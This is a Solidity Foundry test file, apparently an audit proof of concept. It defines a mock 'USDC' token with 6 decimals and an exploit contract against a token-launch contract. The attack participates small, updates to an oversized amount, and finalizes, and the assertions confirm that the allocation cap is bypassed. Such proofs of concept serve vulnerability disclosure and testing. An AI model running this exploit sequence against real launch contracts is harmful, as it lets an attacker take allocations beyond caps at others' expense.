// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";
import "@openzeppelin/contracts/token/ERC20/IERC20.sol";

contract Token6_231_L11_r1 is IERC20 {
    string public constant name = "USDC";
    string public constant symbol = "USDC";
    uint8 public constant decimals = 6;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amt) external {
        balanceOf[to] += amt;
        totalSupply += amt;
        emit Transfer(address(0), to, amt);
    }

    function transfer(address to, uint256 amt) external returns (bool) {
        balanceOf[msg.sender] -= amt;
        balanceOf[to] += amt;
        emit Transfer(msg.sender, to, amt);
        return true;
    }

    function approve(address s, uint256 amt) external returns (bool) {
        allowance[msg.sender][s] = amt;
        emit Approval(msg.sender, s, amt);
        return true;
    }

    function transferFrom(address f, address t, uint256 amt) external returns (bool) {
        allowance[f][msg.sender] -= amt;
        balanceOf[f] -= amt;
        balanceOf[t] += amt;
        emit Transfer(f, t, amt);
        return true;
    }
}

contract Exploit_231_L11_r1 is ExhibitHarness {
    Token6_231_L11_r1 token6;
    address attacker = address(0xA11CE);
    bytes32 constant USER_ID = keccak256("attacker-user");
    bytes32 constant PART_ID_1 = keccak256("part1");
    bytes32 constant PART_ID_2 = keccak256("part2");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _setupGroupAndToken();
        _participateSmall();
        _updateOversized();
        _finalize();
        ParticipationInfo memory info = launch.getParticipationInfo(PART_ID_2);
        assertGt(info.tokenAmount, 3000 * 10 ** 18, "cap bypassed");
        assertTrue(info.isFinalized, "oversized allocation finalized");
    }

    function _setupGroupAndToken() private {
        _setupLaunchGroup();
        token6 = new Token6_231_L11_r1();
        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(token6),
            CurrencyConfig({tokenPriceBps: 1e6, isEnabled: true})
        );
        token6.mint(attacker, 10_000_000e6);
    }

    function _participateSmall() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: PART_ID_1,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: 500e18,
            currency: address(token6),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(attacker);
        token6.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _updateOversized() private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: PART_ID_1,
            newLaunchParticipationId: PART_ID_2,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: 5000e18,
            currency: address(token6),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(attacker);
        launch.updateParticipation(req, sig);
    }

    function _finalize() private {
        bytes32[] memory ids = new bytes32[](1);
        ids[0] = PART_ID_2;
        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, ids);
    }
}
